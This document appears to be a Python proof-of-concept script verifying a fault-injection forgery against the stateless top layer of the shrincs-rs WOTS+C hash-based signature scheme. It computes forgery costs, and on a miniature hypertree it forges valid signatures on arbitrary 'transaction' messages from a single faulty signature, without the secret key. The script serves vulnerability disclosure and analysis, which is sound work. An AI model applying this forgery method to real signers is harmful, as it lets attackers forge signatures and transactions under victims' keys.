#!/usr/bin/env python3
"""Standalone stdlib Python 3 verification for XuJiandong/shrincs-rs stateless top-layer WOTS+C fault:
1. Exact combinatorial DP for offline top-layer (D - 1) SL_WOTS_GRIND forgery cost on
   SHRINCS_B / SHRINCS_B32 (W=256, L=16, SWN=2040) and SHRINCS_L (W=4, L=64, SWN=140),
   including unfaulted controls (N_dom == 1).
2. End-to-end miniature D = 2 stateless hypertree reproduction (W=16, L=4, SWN=30, H'=2)
   mirroring src/shrincs.rs, src/xmss.rs, src/wots_c.rs, and src/pors_fp.rs, showing:
   - Clean control: unfaulted signature passes verify_stateless == True.
   - Single-fault witness: 1-step chain-0 fault at top layer D - 1 fails verify_stateless == False,
     yet without sk_seed and with zero retry an offline observer varies a top sibling of an
     attacker-owned layer-(D - 2) subtree at O(1) amortized hash cost, forges a valid layer-(D - 1)
     WOTS+C signature under PK.sl, and signs arbitrary messages M2 and M3 with all-zero dummy
     PORS+FP bytes (grinding r to hit leaf_idx[D - 1] == idx* and PORS octopus acceptance) that
     both pass verify_stateless == True.
"""
import hashlib
import math
import struct

N = 16
SL_WOTS_HASH = 0x0B
SL_WOTS_PK = 0x0C
SL_TREE = 0x0D
SL_WOTS_GRIND = 0x0E
SL_H_MSG = 0x0F
SL_WOTS_PRF = 0x10
ROOT = 0x11


def n_dom_dp(w: int, swn: int, h: list[int]) -> int:
    """Exact count of base-w vectors d in [0, w-1]^L with sum(d) == swn and d_i >= h_i."""
    deficit = swn - sum(h)
    if deficit < 0:
        return 0
    dp = [0] * (deficit + 1)
    dp[0] = 1
    for hi in h:
        cap = (w - 1) - hi
        ndp = [0] * (deficit + 1)
        running = 0
        for s in range(deficit + 1):
            running += dp[s]
            if s - cap - 1 >= 0:
                running -= dp[s - cap - 1]
            ndp[s] = running
        dp = ndp
    return dp[deficit]


def run_dp_table():
    print("=== Exact DP: Top-layer (D - 1) WOTS+C offline SL_WOTS_GRIND forgery cost ===")
    # Clean unfaulted controls: when sum(h) == SWN, only d == h dominates (N_dom == 1).
    ctrl_b = n_dom_dp(256, 2040, [128] * 8 + [127] * 8)
    ctrl_l = n_dom_dp(4, 140, [3] * 12 + [2] * 52)
    assert ctrl_b == 1 and ctrl_l == 1
    print(f"  CONTROL unfaulted SHRINCS_B/B32 (sum=2040): N_dom={ctrl_b} (cost=2^128.00)")
    print(f"  CONTROL unfaulted SHRINCS_L     (sum=140) : N_dom={ctrl_l} (cost=2^128.00)")

    cases = [
        ("SHRINCS_B/B32 (W=256,L=16,SWN=2040)", 256, 2040, "chain 0 short by 1",
         [127] + [128] * 7 + [127] * 8),
        ("SHRINCS_B/B32 (W=256,L=16,SWN=2040)", 256, 2040, "chain 0 short by 64 (d0=255->191)",
         [191] + [119] * 15),
        ("SHRINCS_B/B32 (W=256,L=16,SWN=2040)", 256, 2040, "full skip avg chain (d0=128->0)",
         [0] + [128] * 7 + [127] * 8),
        ("SHRINCS_B/B32 (W=256,L=16,SWN=2040)", 256, 2040, "full skip max chain (d0=255->0)",
         [0] + [119] * 15),
        ("SHRINCS_B/B32 (W=256,L=16,SWN=2040)", 256, 2040, "skipped grind sum check (1-sigma sum=1744)",
         [109] * 16),
        ("SHRINCS_B/B32 (W=256,L=16,SWN=2040)", 256, 2040, "skipped grind sum check (2-sigma sum=1448)",
         [91] * 8 + [90] * 8),
        ("SHRINCS_L (W=4,L=64,SWN=140)", 4, 140, "full skip max chain (d0=3->0)",
         [0] + [3] * 11 + [2] * 52),
        ("SHRINCS_L (W=4,L=64,SWN=140)", 4, 140, "skipped grind sum check (uniform sum=96)",
         [0] * 16 + [1] * 16 + [2] * 16 + [3] * 16),
    ]
    for param, w, swn, label, h in cases:
        cnt = n_dom_dp(w, swn, h)
        log2_cnt = math.log2(cnt)
        cost_bits = 128.0 - log2_cnt
        print(f"  {param} | {label}: N_dom={cnt} (2^{log2_cnt:.2f}), cost=2^{cost_bits:.2f}")


# Miniature D=2 stateless hypertree (W=16, L=4, SWN=30, H'=2) mirroring XuJiandong/shrincs-rs
W_M, L_M, SWN_M, HP_M = 16, 4, 30, 2
PORS_M_MAX = 4


def base_ctx(pk_seed: bytes):
    h = hashlib.sha256()
    h.update(pk_seed)
    h.update(b"\x00" * 48)
    return h


def h_n(ctx, *parts: bytes) -> bytes:
    c = ctx.copy()
    for p in parts:
        c.update(p)
    return c.digest()[:N]


def mk_adrs(layer: int, tree: int, typ: int, w1: int = 0, w2: int = 0, w3: int = 0) -> bytes:
    return struct.pack(">IIQIIII", layer, 0, tree, typ, w1, w2, w3)


def base_w_mini(buf: bytes) -> list[int]:
    return [buf[0] >> 4, buf[0] & 0xF, buf[1] >> 4, buf[1] & 0xF]


def chain_mini(m: bytes, start: int, steps: int, ctx, layer: int, tree: int, kp: int, ch: int) -> bytes:
    out = m
    for i in range(start, start + steps):
        out = h_n(ctx, mk_adrs(layer, tree, SL_WOTS_HASH, kp, ch, i), out)
    return out


def wots_pk_gen_mini(sk_seed: bytes, ctx, layer: int, tree: int, kp: int) -> bytes:
    pks = []
    for i in range(L_M):
        sk_i = h_n(ctx, mk_adrs(layer, tree, SL_WOTS_PRF, kp, i, 0), sk_seed)
        pks.append(chain_mini(sk_i, 0, W_M - 1, ctx, layer, tree, kp, i))
    return h_n(ctx, mk_adrs(layer, tree, SL_WOTS_PK, kp, 0, 0), *pks)


def wots_digest_mini(digest: bytes, ctx, layer: int, tree: int, kp: int, ctr: int):
    res = h_n(ctx, mk_adrs(layer, tree, SL_WOTS_GRIND, kp, 0, 0), digest, struct.pack(">I", ctr))
    d = base_w_mini(res)
    return d if sum(d) == SWN_M else None


def wots_sign_internal_mini(digest: bytes, sk_seed: bytes, ctx, layer: int, tree: int, kp: int, fault_chain0: int = 0):
    for ctr in range(1 << 24):
        d = wots_digest_mini(digest, ctx, layer, tree, kp, ctr)
        if d is not None:
            chains = []
            for i in range(L_M):
                sk_i = h_n(ctx, mk_adrs(layer, tree, SL_WOTS_PRF, kp, i, 0), sk_seed)
                steps = max(0, d[i] - fault_chain0) if i == 0 else d[i]
                chains.append(chain_mini(sk_i, 0, steps, ctx, layer, tree, kp, i))
            return (ctr, chains, d)
    raise RuntimeError("grind failed")


def wots_pk_from_sig_internal_mini(sig_tuple, digest: bytes, ctx, layer: int, tree: int, kp: int):
    ctr, chains = sig_tuple
    d = wots_digest_mini(digest, ctx, layer, tree, kp, ctr)
    if d is None:
        return None
    pks = []
    for i in range(L_M):
        pks.append(chain_mini(chains[i], d[i], (W_M - 1) - d[i], ctx, layer, tree, kp, i))
    return h_n(ctx, mk_adrs(layer, tree, SL_WOTS_PK, kp, 0, 0), *pks)


def build_xmss_tree_mini(sk_seed: bytes, ctx, layer: int, tree: int):
    lvl0 = [wots_pk_gen_mini(sk_seed, ctx, layer, tree, i) for i in range(1 << HP_M)]
    levels = [lvl0]
    cur = lvl0
    for h in range(1, HP_M + 1):
        nxt = []
        for j in range(len(cur) // 2):
            nxt.append(h_n(ctx, mk_adrs(layer, tree, SL_TREE, 0, h, j), cur[2 * j], cur[2 * j + 1]))
        levels.append(nxt)
        cur = nxt
    return levels


def xmss_auth_from_levels(levels, idx: int) -> list[bytes]:
    return [levels[h][(idx >> h) ^ 1] for h in range(HP_M)]


def xmss_pk_from_sig_mini(wots_sig, auth, digest: bytes, ctx, layer: int, tree: int, idx: int):
    node = wots_pk_from_sig_internal_mini(wots_sig, digest, ctx, layer, tree, idx)
    if node is None:
        return None
    cur_idx = idx
    for h in range(HP_M):
        sib = auth[h]
        pair = (node, sib) if (cur_idx & 1) == 0 else (sib, node)
        node = h_n(ctx, mk_adrs(layer, tree, SL_TREE, 0, h + 1, cur_idx >> 1), pair[0], pair[1])
        cur_idx >>= 1
    return node


def parse_idx_mini(digest32: bytes):
    idx = digest32[0] & ((1 << (2 * HP_M)) - 1)  # 4-bit HSL
    leaf0 = idx & ((1 << HP_M) - 1)
    tree0 = idx >> HP_M
    leaf1 = tree0 & ((1 << HP_M) - 1)
    tree1 = tree0 >> HP_M  # always 0
    return (tree0, leaf0, tree1, leaf1)


def pors_octopus_len_mini(digest32: bytes):
    """Models src/shrincs.rs L540-556: returns octopus auth count <= PORS_M_MAX or None."""
    a_len = (digest32[1] & 0x07)  # 0..7; accepted iff <= PORS_M_MAX
    return a_len if a_len <= PORS_M_MAX else None


def verify_stateless_mini(msg: bytes, sig, pk_seed: bytes, pk_root: bytes) -> bool:
    sf, r, pors_blob, xmss0, xmss1 = sig
    ctx = base_ctx(pk_seed)
    digest32 = hashlib.sha256(pk_seed + b"\x00" * 48 + mk_adrs(0, 0, SL_H_MSG) + r + pk_root + msg).digest()

    # Enforce PORS octopus acceptance and unused-tail zero padding (src/shrincs.rs L540-556)
    a_len = pors_octopus_len_mini(digest32)
    if a_len is None:
        return False
    expected_len = (1 + PORS_M_MAX) * N
    if len(pors_blob) != expected_len:
        return False
    unused_tail = pors_blob[(1 + a_len) * N:]
    if any(b != 0 for b in unused_tail):
        return False

    tree0, leaf0, tree1, leaf1 = parse_idx_mini(digest32)
    pors_pk = hashlib.sha256(pk_seed + struct.pack(">II", tree0, leaf0) + pors_blob[:(1 + a_len) * N]).digest()[:N]
    root0 = xmss_pk_from_sig_mini(xmss0[0], xmss0[1], pors_pk, ctx, 0, tree0, leaf0)
    if root0 is None:
        return False
    sl = xmss_pk_from_sig_mini(xmss1[0], xmss1[1], root0, ctx, 1, tree1, leaf1)
    if sl is None:
        return False
    root = h_n(ctx, mk_adrs(0, 0, ROOT), sf, sl)
    return root == pk_root


def run_e2e():
    print("\n=== End-to-End Top-Layer (D - 1) Single-Fault Arbitrary-Subtree Forgery ===")
    sk_seed = bytes(range(0x00, 0x10))
    pk_seed = bytes(range(0x20, 0x30))
    sf_root = b"\x11" * N
    ctx = base_ctx(pk_seed)

    # KeyGen: top layer (layer=1, tree=0)
    top_levels = build_xmss_tree_mini(sk_seed, ctx, 1, 0)
    pk_sl = top_levels[-1][0]
    pk_root = h_n(ctx, mk_adrs(0, 0, ROOT), sf_root, pk_sl)

    # Honest sign of M1 (pick r1 satisfying octopus predicate)
    m1 = b"victim message M1"
    r1 = None
    for rc in range(100):
        cand_r = struct.pack(">Q", rc + 1) + b"\x00" * 24
        d_cand = hashlib.sha256(pk_seed + b"\x00" * 48 + mk_adrs(0, 0, SL_H_MSG) + cand_r + pk_root + m1).digest()
        a_len1 = pors_octopus_len_mini(d_cand)
        if a_len1 is not None:
            r1 = cand_r
            d1 = d_cand
            break
    assert r1 is not None
    tree0, leaf0, tree1, leaf1 = parse_idx_mini(d1)
    pors_blob1 = (b"\xAA" * ((1 + a_len1) * N)) + (b"\x00" * ((PORS_M_MAX - a_len1) * N))
    pors_pk1 = hashlib.sha256(pk_seed + struct.pack(">II", tree0, leaf0) + pors_blob1[:(1 + a_len1) * N]).digest()[:N]
    l0_levels = build_xmss_tree_mini(sk_seed, ctx, 0, tree0)
    wots0 = wots_sign_internal_mini(pors_pk1, sk_seed, ctx, 0, tree0, leaf0)
    xmss0 = ((wots0[0], wots0[1]), xmss_auth_from_levels(l0_levels, leaf0))
    root0 = l0_levels[-1][0]

    # Control: clean layer-1 signature
    wots1_clean = wots_sign_internal_mini(root0, sk_seed, ctx, 1, 0, leaf1, fault_chain0=0)
    xmss1_clean = ((wots1_clean[0], wots1_clean[1]), xmss_auth_from_levels(top_levels, leaf1))
    sig_clean = (sf_root, r1, pors_blob1, xmss0, xmss1_clean)
    ok_clean = verify_stateless_mini(m1, sig_clean, pk_seed, pk_root)
    assert ok_clean is True
    print(f"Control clean M1 verify_stateless = {ok_clean}")

    # Faulted: shorten chain 0 by 1 step at layer 1 (D - 1)
    wots1_fault = wots_sign_internal_mini(root0, sk_seed, ctx, 1, 0, leaf1, fault_chain0=1)
    fault_heights = [max(0, wots1_fault[2][0] - 1)] + wots1_fault[2][1:]
    xmss1_fault = ((wots1_fault[0], wots1_fault[1]), xmss_auth_from_levels(top_levels, leaf1))
    sig_fault = (sf_root, r1, pors_blob1, xmss0, xmss1_fault)
    ok_fault = verify_stateless_mini(m1, sig_fault, pk_seed, pk_root)
    assert ok_fault is False
    print(f"Faulted M1 (layer D-1 leaf={leaf1}, d={wots1_fault[2]} -> h={fault_heights}) "
          f"verify_stateless = {ok_fault}")

    # Offline observer (holds ONLY pk_seed, pk_root, sig_fault; ZERO sk_seed, ZERO retry):
    # Precompute left half of an attacker-owned layer-0 subtree (leaves 0..1); vary the right top
    # sibling node at O(1) hash cost per candidate R_att (amortized across ctr' trials).
    fault_chains = xmss1_fault[0][1]
    top_auth = xmss1_fault[1]
    att_seed = hashlib.sha256(b"observer-owned-subtree-seed").digest()[:N]
    base_att_levels = build_xmss_tree_mini(att_seed, ctx, 0, leaf1)
    left_subroot = base_att_levels[HP_M - 1][0]

    trials = 0
    forged_xmss1 = None
    forged_right_sibling = None
    for sib_idx in range(10000):
        cand_right = hashlib.sha256(b"right_sib_" + struct.pack(">I", sib_idx)).digest()[:N]
        r_att = h_n(ctx, mk_adrs(0, leaf1, SL_TREE, 0, HP_M, 0), left_subroot, cand_right)
        for ctr_att in range(256):
            trials += 1
            d_att = wots_digest_mini(r_att, ctx, 1, 0, leaf1, ctr_att)
            if d_att is not None and all(d_att[i] >= fault_heights[i] for i in range(L_M)):
                forged_chains = [
                    chain_mini(fault_chains[i], fault_heights[i], d_att[i] - fault_heights[i],
                               ctx, 1, 0, leaf1, i)
                    for i in range(L_M)
                ]
                forged_xmss1 = ((ctr_att, forged_chains), top_auth)
                forged_right_sibling = cand_right
                print(f"Forged top-layer WOTS+C on observer subtree R_att={r_att.hex()} in {trials} trials "
                      f"(d_att={d_att}, deltas={[d_att[i]-fault_heights[i] for i in range(L_M)]})")
                break
        if forged_xmss1 is not None:
            break

    assert forged_xmss1 is not None
    # Replace top right sibling in observer's layer-0 tree; leaves 0..1 are fully owned under R_att!
    att_levels = [list(lvl) for lvl in base_att_levels]
    att_levels[HP_M - 1][1] = forged_right_sibling
    att_levels[HP_M][0] = h_n(ctx, mk_adrs(0, leaf1, SL_TREE, 0, HP_M, 0), left_subroot, forged_right_sibling)

    # Forge unlimited arbitrary messages M2 and M3 under observer's subtree with all-zero dummy PORS+FP bytes:
    for label, msg_att in [("M2", b"arbitrary forged tx #1"), ("M3", b"arbitrary forged tx #2")]:
        found_msg = False
        for r_ctr in range(2000):
            r_att_msg = struct.pack(">Q", r_ctr) + b"\x00" * 24
            dig = hashlib.sha256(pk_seed + b"\x00" * 48 + mk_adrs(0, 0, SL_H_MSG) + r_att_msg + pk_root + msg_att).digest()
            a_len = pors_octopus_len_mini(dig)
            t0, l0, t1, l1 = parse_idx_mini(dig)
            # Require leaf_idx[1] == leaf1, PORS octopus acceptance, and leaf0 in owned left half (l0 < 2)
            if a_len is not None and l1 == leaf1 and l0 < (1 << (HP_M - 1)):
                assert t0 == leaf1
                dummy_pors = b"\x00" * ((1 + PORS_M_MAX) * N)
                pors_pk_att = hashlib.sha256(pk_seed + struct.pack(">II", t0, l0) + dummy_pors[:(1 + a_len) * N]).digest()[:N]
                wots0_att = wots_sign_internal_mini(pors_pk_att, att_seed, ctx, 0, t0, l0)
                xmss0_att = ((wots0_att[0], wots0_att[1]), xmss_auth_from_levels(att_levels, l0))
                sig_att = (sf_root, r_att_msg, dummy_pors, xmss0_att, forged_xmss1)
                ok = verify_stateless_mini(msg_att, sig_att, pk_seed, pk_root)
                print(f"Forged {label} ({msg_att.decode()!r}, tree0={t0}, leaf0={l0}, leaf1={l1}, "
                      f"pors_a_len={a_len}, all_zero_pors=True): verify_stateless = {ok}")
                assert ok is True
                found_msg = True
                break
        assert found_msg


if __name__ == "__main__":
    run_dp_table()
    run_e2e()
